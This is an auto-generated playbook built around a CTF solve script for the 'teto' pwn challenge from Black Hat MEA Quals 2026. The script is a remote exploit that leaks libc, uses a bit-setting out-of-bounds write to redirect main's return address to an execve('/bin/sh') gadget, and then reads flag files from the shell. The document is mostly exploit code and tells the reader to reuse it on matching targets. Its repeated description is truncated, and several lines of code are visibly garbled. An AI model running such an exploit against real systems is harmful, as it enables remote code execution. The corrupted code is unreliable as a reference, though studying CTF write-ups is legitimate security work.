# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6E9DF031B5273121`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/teto/solve/solve.py
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/teto/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

teto  -  Black Hat MEA Quals 2026  (pwn)
Full remote exploit.  Only the port changes between instances.

    python3 solve.py 22056                     # host defaults to tcp.flagyard.com
    python3 solve.py tcp.flagyard.com 22056
    python3 solve.py 22056 --shell             # drop into an interactive shell

Needs: python3 + pwntools   (pip install pwntools)

How it works (short version)
----------------------------
* set_cell() accepts y == -1, so a piece locked ABOVE the board writes
  stage[(x>>3)-2] |= 1 30 -> 94 (render row 8 == stage[96..105] = main's saved
return address = libc+0x2a1ca) -> 2142, then OR one bit into main's saved rbp
(stage+88, |8 makes argv[1] NULL) and six bits into main's saved return
address, turning it into libc+0xef3ea - execvpe's execve("/bin/sh", ...) tail.
Force a topout and main returns straight into it.

The writes can only SET bits, so the target mus

## Concept

teto  -  Black Hat MEA Quals 2026  (pwn)
Full remote exploit.  Only the port changes between instances.

    python3 solve.py 22056                     # host defaults to tcp.flagyard.com
    python3 solve.py tcp.flagyard.com 22056
    python3 solve.py 22056 --shell             # drop into an interactive shell

Needs: python3 + pwntools   (pip install pwntools)

How it works (short version)
----------------------------
* set_cell() accepts y == -1, so a piece locked ABOVE the board writes
  stage[(x>>3)-2] |= 1 30 -> 94 (render row 8 == stage[96..105] = main's saved
return address = libc+0x2a1ca) -> 2142, then OR one bit into main's saved rbp
(stage+88, |8 makes argv[1] NULL) and six bits into main's saved return
address, turning it into libc+0xef3ea - execvpe's execve("/bin/sh", ...) tail.
Force a topout and main returns straight into it.

The writes can only SET bits, so the target mus

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

teto  -  Black Hat MEA Quals 2026  (pwn)
Full remote exploit.  Only the port changes between instances.

    python3 solve.py 22056                     # host defaults to tcp.flagyard.com
    python3 solve.py tcp.flagyard.com 22056
    python3 solve.py 22056 --shell             # drop into an interactive shell

Needs: python3 + pwntools   (pip install pwntools)

How it works (short version)
----------------------------
* set_cell() accepts y == -1, so a piece locked ABOVE the board writes
  stage[(x>>3)-2] |= 1 30 -> 94 (render row 8 == stage[96..105] = main's saved
return address = libc+0x2a1ca) -> 2142, then OR one bit into main's saved rbp
(stage+88, |8 makes argv[1] NULL) and six bits into main's saved return
address, turning it into libc+0xef3ea - execvpe's execve("/bin/sh", ...) tail.
Force a topout and main returns straight into it.

The writes can only SET bits, so the target mus

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
teto  -  Black Hat MEA Quals 2026  (pwn)
Full remote exploit.  Only the port changes between instances.

    python3 solve.py 22056                     # host defaults to tcp.flagyard.com
    python3 solve.py tcp.flagyard.com 22056
    python3 solve.py 22056 --shell             # drop into an interactive shell

Needs: python3 + pwntools   (pip install pwntools)

How it works (short version)
----------------------------
* set_cell() accepts y == -1, so a piece locked ABOVE the board writes
  stage[(x>>3)-2] |= 1 30 -> 94 (render row 8 == stage[96..105] = main's saved
return address = libc+0x2a1ca) -> 2142, then OR one bit into main's saved rbp
(stage+88, |8 makes argv[1] NULL) and six bits into main's saved return
address, turning it into libc+0xef3ea - execvpe's execve("/bin/sh", ...) tail.
Force a topout and main returns straight into it.

The writes can only SET bits, so the target must be a bitwise superset of the
original.  The remote maps libc 2 MB-aligned, which fixes the low 21 bits and
makes that test a constant - the exploit is deterministic, not a lottery.
"""
import re, sys, time

from pwn import context, remote, process, log

from teto_sim import Session, piece_seq
from bot import choose, clone
from exploit import build_setup, write_keys, frames, parse_row, bits_of, RET_OFF

context.log_level = 'info'

DEFAULT_HOST = "tcp.flagyard.com"
RET_SLOT = 96          # stage offset of main's saved return address
RBP_SLOT = 88          # stage offset of main's saved rbp
GADGET   = 0xef3ea     # execvpe: execve("/bin/sh", {"/bin/sh", NULL}, envp)
NBITS    = 6           # popcount((libc+GADGET) & ~(libc+RET_OFF))
FLAG_RE  = re.compile(r"BHFlagY\{[^}\n]{0,200}\}")

# ---------------------------------------------------------------- plan -----
def play_to_I(sess, keys):
    while sess.p.kind != 0:
        k = choose(sess, allow_clears=False)
        if k is None:
            raise RuntimeError("bot stuck")
        if sess.send(k) >3)-2] |= 1= 0
    keys.append(k)

def build_plan():
    """Deterministic, so it is computed once and reused for every attempt.

    part1 deliberately ends on a NON-I piece: placements are insensitive to a
    stray gravity tick while the top rows are empty, but an entry-kick write
    needs its piece to still be sitting at y == -2."""
    setup, s = build_setup()
    p1 = [setup]
    do_write(s, p1, 4)                       # width |= 16   -> 30
    do_write(s, p1, 6)                       # width |= 64   -> 94  (leak stride 12)
    while s.p.kind == 0:
        k = choose(s, allow_clears=False)
        if k is None:
            raise RuntimeError("bot stuck at boundary")
        assert s.send(k) >= 0
        p1.append(k)

    segs, pre = [], []
    do_write(s, pre, 11)                     # width |= 2048 -> 2142 (range ~+265)
    do_write(s, pre, 8 * (RBP_SLOT + 2) + 3)  # rbp |= 8 -> argv[1] == NULL
    play_to_I(s, pre)
    segs.append("".join(pre))
    for i in range(NBITS):                   # 6 gadget bits, x_cell filled at runtime
        assert s.send(write_keys(8 * (RET_SLOT + 2) + i)) >= 0
        f = []
        if i  instant topout
    return "".join(p1), segs

# ---------------------------------------------------------------- io -------
def stream(io, data, chunk=768, settle=0.35, minwait=0.6):
    """Send while draining, so the peer never blocks writing frames back."""
    buf = b""
    for i in range(0, len(data), chunk):
        io.send(data[i:i + chunk])
        try:
            buf += io.recv(timeout=0.01)
        except EOFError:
            return buf
        except Exception:
            pass
    deadline, last = time.time() + minwait, time.time()
    while True:
        try:
            d = io.recv(timeout=0.1)
        except EOFError:
            break
        except Exception:
            d = b""
        if d:
            buf += d
            last = time.time()
        if time.time() - last > settle and time.time() > deadline:
            break
    return buf

def find_leak(buf):
    """Row 8 of a width-94 frame is stage[96..105]: main's saved return address."""
    for fr in frames(buf):
        if len(fr)  0x100000000 and (libc & 0xfff) == 0:
            return ret, libc
    return None, None

def attempt(io, part1, segs, verbose=False):
    ret, libc = find_leak(stream(io, part1.encode(), settle=0.3))
    if ret is None:
        return None, "no leak frame"
    tgt = libc + GADGET
    if verbose:
        log.info("libc %#x  ret %#x  ->  gadget %#x" % (libc, ret, tgt))
    if (tgt & ret) != ret:                   # OR-only: need a bitwise superset
        return False, "libc %#x not reachable" % libc
    bits = bits_of(tgt & ~ret, RET_SLOT)
    if len(bits) != NBITS:
        return False, "unexpected bit count %d" % len(bits)
    out = [segs[0]]
    for i, (off, bit) in enumerate(bits):
        out.append(write_keys(8 * (off + 2) + bit))
        out.append(segs[i + 1])
    stream(io, "".join(out).encode(), settle=0.4)
    return True, "libc %#x" % libc

def read_flag(io):
    """The game can swallow a few bytes before execve lands, so re-ask a few
    times and in a couple of shapes."""
    out = ""
    time.sleep(0.6)                      # let execve settle before typing
    for cmd in (b"\ncat /flag*\n",
                b"\n\ncat /flag*\n",
                b"\n\nfor f in /flag*; do cat $f; done\n",
                b"\ncat /flag* /*.txt 2>/dev/null; ls /\n"):
        try:
            io.send(cmd)
        except Exception:
            break
        time.sleep(1.2)
        try:
            out += io.recvrepeat(1.2).decode("latin1", "replace")
        except Exception:
            break
        m = FLAG_RE.search(out)
        if m:
            return m.group(0), out
    return None, out

# ---------------------------------------------------------------- main -----
def main():
    args = [a for a in sys.argv[1:] if not a.startswith("-")]
    interactive = "--shell" in sys.argv
    local = "--local" in sys.argv
    if not args and not local:
        print(__doc__.strip().split("\n\n")[1])
        sys.exit(1)
    if local:
        import os
        here = os.path.dirname(os.path.abspath(__file__))
        names = ("challenge/teto_patched", "../teto_patched", "teto_patched",
                 "challenge/teto", "../teto", "teto")
        cand = [os.path.join(here, n) for n in names]
        binary = next((c for c in cand if os.path.exists(c)), None)
        if binary is None:
            log.failure("no teto binary found (looked in: %s)" % ", ".join(names))
            sys.exit(1)
        if not binary.endswith("_patched"):
            log.warning("using %s with the SYSTEM libc - the hardcoded offsets are "
                        "for the target glibc 2.39, so the leak check will fail. "
                        "patchelf --set-interpreter ./ld.so --set-rpath . a copy "
                        "named teto_patched to test for real." % os.path.basename(binary))
        mk, where = (lambda: process(binary)), "local %s" % os.path.basename(binary)
    else:
        host, port = ((DEFAULT_HOST, int(args[0])) if len(args) == 1
                      else (args[0], int(args[1])))
        mk, where = (lambda: remote(host, port)), "%s:%d" % (host, port)

    log.info("precomputing the deterministic plan ...")
    part1, segs = build_plan()
    log.info("plan ready (%d setup keys); target %s" % (len(part1), where))

    dead = 0
    for n in range(1, 41):
        try:
            io = mk()
            dead = 0
        except Exception:
            dead += 1
            if dead >= 3:
                log.failure("cannot reach %s - is the instance still running "
                            "and the port correct?" % where)
                return
            time.sleep(2)
            continue
        try:
            ok, msg = attempt(io, part1, segs, verbose=(n == 1))
            if ok is True:
                log.success("attempt %d: shell (%s)" % (n, msg))
                if interactive:
                    io.interactive()
                    return
                flag, out = read_flag(io)
                if flag:
                    print("\n\033[1;32m%s\033[0m\n" % flag)
                    return
                log.warning("shell but no flag yet; tail: %r" % out[-160:])
            else:
                log.info("attempt %d: %s" % (n, msg))
        except Exception as e:
            log.warning("attempt %d: %s" % (n, e))
        finally:
            try:
                io.close()
            except Exception:
                pass
    log.failure("no flag after 40 attempts")

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/teto/solve/solve.py`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/teto/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
